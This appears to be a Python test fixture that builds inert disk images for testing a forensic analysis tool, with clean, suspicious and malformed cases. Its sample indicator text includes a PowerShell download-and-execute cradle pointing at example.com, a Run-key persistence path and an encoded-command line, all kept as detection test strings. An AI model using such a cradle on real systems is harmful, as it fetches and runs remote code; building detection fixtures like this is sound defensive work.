"""Builds small, HARMLESS RAW disk images (pure Python, no root, no external tools needed).

Run:  python tests/disk_image_factory.py        -> writes ./samples/disk/*.dd|*.img

The images contain only inert data: plain text, the project's own inert PE/PDF samples (never executed),
a text file with example IOCs (example.com / 203.0.113.0/24 documentation addresses) and the harmless
STATIC_ENGINE_TEST_MARKER string already used by the project's YARA test rule.

Images written:
  clean_mbr_fat16.dd         MBR + one FAT16 partition, benign files only
  suspicious_mbr_fat16.dd    MBR + two FAT16 partitions: nested dirs, IOCs, inert PE, disguised files, a deleted file
  suspicious_gpt_fat16.dd    GPT + one FAT16 partition (same suspicious content)
  superfloppy_fat16.img      FAT16 filesystem directly at offset 0 (no partition table)
  ext4_superfloppy.img       ext4 filesystem (only if the 'mke2fs' tool is installed)
  negative_not_a_disk.dd     text file renamed .dd (must fail cleanly)
  negative_vmdk_header.dd    VMDK header (must be rejected as non-RAW)
  negative_truncated.dd      first 1 MiB of clean_mbr_fat16.dd, cut inside the partition
"""
import math
import random
import shutil
import struct
import subprocess
import sys
import tempfile
import uuid
import zlib
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent.parent))
from tests.sample_factory import MARKER, build_elf, build_pdf, build_pe  # noqa: E402

SECTOR = 512
IOC_TEXT = (
    MARKER + b"\n"
    b"Contact: analyst@example.com\n"
    b"Beacon URL: http://example.com/gate.php\n"
    b"Server IP: 203.0.113.45\n"
    b"Registry: HKEY_CURRENT_USER\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\n"
    b"Drop path: C:\\Users\\Public\\payload_test.exe\n"
    b"Command: powershell.exe -NoProfile -EncodedCommand AAAA\n"
    b"Cradle: (New-Object Net.WebClient).DownloadString('http://example.com/a.ps1') | Invoke-Expression\n"
)


class Deleted:
    """Marks a FAT file whose directory entry is flagged deleted (its data stays on disk)."""

    def __init__(self, data: bytes):
        self.data = data


# ------------------------------------------------------------------ FAT16
def _dos_dt(year=2024, month=1, day=15, hour=10, minute=30, second=0):
    return ((year - 1980) << 9) | (month << 5) | day, (hour << 11) | (minute << 5) | (second // 2)


def _short_name(name: str) -> bytes:
    stem, _, ext = name.upper().partition(".")
    assert 1 <= len(stem) <= 8 and len(ext) <= 3, f"not an 8.3 name: {name}"
    return stem.ljust(8).encode("ascii") + ext.ljust(3).encode("ascii")


class Fat16Builder:
    SPC = 1  # sectors per cluster (512-byte clusters keep the images small)

    def __init__(self, total_sectors=8400, hidden_sectors=0, label="TESTVOL"):
        self.total = total_sectors
        self.hidden = hidden_sectors
        self.label = label
        self.root_entries = 512
        self.root_sectors = self.root_entries * 32 // SECTOR
        fat_sectors = 1
        while True:
            data_start = 1 + 2 * fat_sectors + self.root_sectors
            clusters = (self.total - data_start) // self.SPC
            needed = math.ceil((clusters + 2) * 2 / SECTOR)
            if needed <= fat_sectors:
                break
            fat_sectors = needed
        assert 4085 <= clusters < 65525, "cluster count must make this FAT16"
        self.fat_sectors, self.data_start, self.clusters = fat_sectors, data_start, clusters
        self.cs = self.SPC * SECTOR
        self.fat = [0] * (clusters + 2)
        self.fat[0], self.fat[1] = 0xFFF8, 0xFFFF
        self.data = bytearray(clusters * self.cs)
        self.next = 2

    def _alloc(self, nbytes, keep_fat=True):
        n = max(1, math.ceil(nbytes / self.cs))
        first = self.next
        assert first + n <= self.clusters + 2, "volume too small"
        for i in range(n):
            self.fat[first + i] = (first + i + 1) if (i < n - 1) else 0xFFFF
            if not keep_fat:
                self.fat[first + i] = 0
        self.next += n
        return first

    def _write(self, cluster, payload: bytes):
        off = (cluster - 2) * self.cs
        self.data[off:off + len(payload)] = payload

    @staticmethod
    def _entry(name83: bytes, attr, cluster, size):
        d, t = _dos_dt()
        return struct.pack("<11sBBBHHHHHHHI", name83, attr, 0, 0, t, d, d, 0, t, d, cluster, size)

    def _emit(self, tree: dict, self_cluster, parent_cluster) -> bytes:
        out = []
        if self_cluster is not None:
            out.append(self._entry(b".".ljust(11), 0x10, self_cluster, 0))
            out.append(self._entry(b"..".ljust(11), 0x10, parent_cluster, 0))
        for name, value in tree.items():
            if isinstance(value, dict):
                cl = self._alloc((len(value) + 2) * 32)
                body = self._emit(value, cl, self_cluster or 0)
                self._write(cl, body)
                out.append(self._entry(_short_name(name), 0x10, cl, 0))
            elif isinstance(value, Deleted):
                entry = bytearray(self._entry(_short_name(name), 0x20, 0, len(value.data)))
                if value.data:
                    cl = self._alloc(len(value.data), keep_fat=False)  # FAT entries freed, as on a real delete
                    self._write(cl, value.data)
                    struct.pack_into("<H", entry, 26, cl)
                entry[0] = 0xE5
                out.append(bytes(entry))
            else:
                cl = self._alloc(len(value)) if value else 0
                if value:
                    self._write(cl, value)
                out.append(self._entry(_short_name(name), 0x20, cl, len(value)))
        return b"".join(out)

    def build(self, tree: dict) -> bytes:
        root = self._emit(tree, None, 0)
        label = self._entry(self.label.upper().ljust(11).encode("ascii"), 0x08, 0, 0)
        root = label + root
        assert len(root) <= self.root_entries * 32, "root directory full"
        boot = bytearray(SECTOR)
        boot[0:3] = b"\xeb\x3c\x90"
        boot[3:11] = b"MSDOS5.0"
        struct.pack_into("<HBHBHHBHHHIIBBBI11s8s", boot, 11,
                         SECTOR, self.SPC, 1, 2, self.root_entries, self.total, 0xF8, self.fat_sectors,
                         32, 2, self.hidden, 0, 0x80, 0, 0x29, 0x1234ABCD,
                         self.label.upper().ljust(11).encode("ascii"), b"FAT16   ")
        boot[510:512] = b"\x55\xaa"
        fat_bytes = b"".join(struct.pack("<H", v) for v in self.fat).ljust(self.fat_sectors * SECTOR, b"\x00")
        image = bytes(boot) + fat_bytes + fat_bytes + root.ljust(self.root_sectors * SECTOR, b"\x00") + bytes(self.data)
        return image.ljust(self.total * SECTOR, b"\x00")


def build_fat16(tree: dict, total_sectors=8400, hidden_sectors=0, label="TESTVOL") -> bytes:
    return Fat16Builder(total_sectors, hidden_sectors, label).build(tree)


# -------------------------------------------------------- partition tables
def build_mbr_disk(volumes, start_lba=2048, part_type=0x06) -> bytes:
    """volumes: list of (bytes). Each FAT16 volume must have been built with the matching hidden_sectors."""
    mbr = bytearray(SECTOR)
    lba, entries, body = start_lba, [], b""
    for i, vol in enumerate(volumes):
        sectors = len(vol) // SECTOR
        entries.append(struct.pack("<B3sB3sII", 0x80 if i == 0 else 0, b"\xfe\xff\xff", part_type,
                                   b"\xfe\xff\xff", lba, sectors))
        body += b"\x00" * ((lba - start_lba) * SECTOR - len(body)) + vol
        lba += sectors
    for i, e in enumerate(entries):
        mbr[446 + 16 * i:446 + 16 * (i + 1)] = e
    mbr[510:512] = b"\x55\xaa"
    return bytes(mbr) + b"\x00" * ((start_lba - 1) * SECTOR) + body


def build_gpt_disk(volumes, start_lba=2048) -> bytes:
    basic_data = uuid.UUID("EBD0A0A2-B9E5-4433-87C0-68B6B72699C7").bytes_le
    sizes = [len(v) // SECTOR for v in volumes]
    total = start_lba + sum(sizes) + 2048
    disk = bytearray(total * SECTOR)
    prot = bytearray(SECTOR)
    prot[446:462] = struct.pack("<B3sB3sII", 0, b"\x00\x02\x00", 0xEE, b"\xfe\xff\xff", 1, min(total - 1, 0xFFFFFFFF))
    prot[510:512] = b"\x55\xaa"
    disk[0:SECTOR] = prot
    entries, lba = bytearray(128 * 128), start_lba
    for i, (vol, n) in enumerate(zip(volumes, sizes)):
        name = f"Data{i}".encode("utf-16-le").ljust(72, b"\x00")
        entries[i * 128:(i + 1) * 128] = (basic_data + uuid.UUID(int=0xA0 + i).bytes_le +
                                          struct.pack("<QQQ", lba, lba + n - 1, 0) + name)
        disk[lba * SECTOR:(lba + n) * SECTOR] = vol
        lba += n
    entries_crc = zlib.crc32(bytes(entries))

    def header(current, backup, entries_lba):
        h = bytearray(92)
        h[0:8] = b"EFI PART"
        struct.pack_into("<IIIIQQQQ16sQIII", h, 8, 0x00010000, 92, 0, 0, current, backup, 34, total - 34,
                         uuid.UUID(int=0xD15C).bytes_le, entries_lba, 128, 128, entries_crc)
        struct.pack_into("<I", h, 16, zlib.crc32(bytes(h)))
        return bytes(h).ljust(SECTOR, b"\x00")

    disk[SECTOR:2 * SECTOR] = header(1, total - 1, 2)
    disk[2 * SECTOR:2 * SECTOR + len(entries)] = entries
    disk[(total - 33) * SECTOR:(total - 33) * SECTOR + len(entries)] = entries
    disk[(total - 1) * SECTOR:total * SECTOR] = header(total - 1, 1, total - 33)
    return bytes(disk)


# ------------------------------------------------------------------ content
def clean_tree() -> dict:
    return {
        "README.TXT": b"Quarterly planning notes. Nothing unusual here.\n",
        "DOCS": {"MEMO.TXT": b"Meeting moved to Thursday at 10:00.\n"},
        "DATA": {"NUMBERS.CSV": b"id,value\n1,10\n2,20\n3,30\n"},
    }


def suspicious_tree() -> dict:
    big = random.Random(1337).randbytes(300 * 1024)   # incompressible: high entropy, also a size-limit test
    return {
        "README.TXT": b"Holiday photos and receipts.\n",
        "EMPTY.TXT": b"",
        "DOCS": {"REPORT.PDF": build_pdf(), "MEMO.TXT": b"Nothing to see.\n"},
        "TOOLS": {
            "MALWARE.EXE": build_pe(),                 # inert PE containing test strings and API names
            "NOTES.TXT": IOC_TEXT,                     # IOC-rich text
            "INVOICE.PDF": build_pe(),                 # PE disguised as a PDF   -> extension mismatch
            "RUN.EXE": b"this is plain text, not an executable\n",   # text disguised as an EXE
            "TOOL.ELF": build_elf(),
        },
        "DEEP": {"A": {"B": {"C": {"DEEP.TXT": MARKER + b" found deep in the tree\n"}}}},
        "BIG.BIN": big,
        "OLD.EXE": Deleted(build_pe()),                # deleted executable
    }


def _fat_partition_pair():
    return build_fat16(suspicious_tree(), hidden_sectors=2048), None


def build_ext4(dest: Path):
    """ext4 image via mke2fs -d (no root needed). Returns False when mke2fs is unavailable."""
    mke2fs = shutil.which("mke2fs")
    if not mke2fs:
        return False
    with tempfile.TemporaryDirectory() as src:
        src = Path(src)
        (src / "docs").mkdir()
        (src / "readme.txt").write_text("plain ext4 file\n")
        (src / "docs" / "notes.txt").write_bytes(IOC_TEXT)
        (src / "payload.pdf").write_bytes(build_pe())
        (src / "empty.txt").write_bytes(b"")
        try:
            (src / "link_to_readme").symlink_to("readme.txt")
        except OSError:
            pass
        subprocess.run([mke2fs, "-q", "-F", "-t", "ext4", "-d", str(src), str(dest), "4M"],
                       check=True, capture_output=True)
    return True


def build_all(out_dir) -> dict:
    out = Path(out_dir)
    out.mkdir(parents=True, exist_ok=True)
    paths = {}

    def write(key, name, data):
        p = out / name
        p.write_bytes(data)
        paths[key] = p

    write("clean", "clean_mbr_fat16.dd", build_mbr_disk([build_fat16(clean_tree(), hidden_sectors=2048)]))
    v1 = build_fat16(suspicious_tree(), total_sectors=8400, hidden_sectors=2048, label="EVIDENCE1")
    v2_start = 2048 + 8400
    v2 = build_fat16({"SECOND.TXT": b"second partition file\n", "NOTES": {"TODO.TXT": b"call back\n"}},
                     total_sectors=8400, hidden_sectors=v2_start, label="EVIDENCE2")
    write("suspicious", "suspicious_mbr_fat16.dd", build_mbr_disk([v1, v2]))
    write("gpt", "suspicious_gpt_fat16.dd", build_gpt_disk([build_fat16(suspicious_tree(), hidden_sectors=2048)]))
    write("superfloppy", "superfloppy_fat16.img", build_fat16(suspicious_tree()))
    if build_ext4(out / "ext4_superfloppy.img"):
        paths["ext4"] = out / "ext4_superfloppy.img"
    write("not_a_disk", "negative_not_a_disk.dd", b"This is only a text file with a .dd extension. " * 40)
    write("vmdk", "negative_vmdk_header.dd", b"KDMV" + b"\x00" * 4096)
    write("truncated", "negative_truncated.dd", paths["clean"].read_bytes()[:1024 * 1024])
    return paths


if __name__ == "__main__":
    target = Path(__file__).resolve().parent.parent / "samples" / "disk"
    for key, path in build_all(target).items():
        print(f"{key:12s} {path}  ({path.stat().st_size} bytes)")
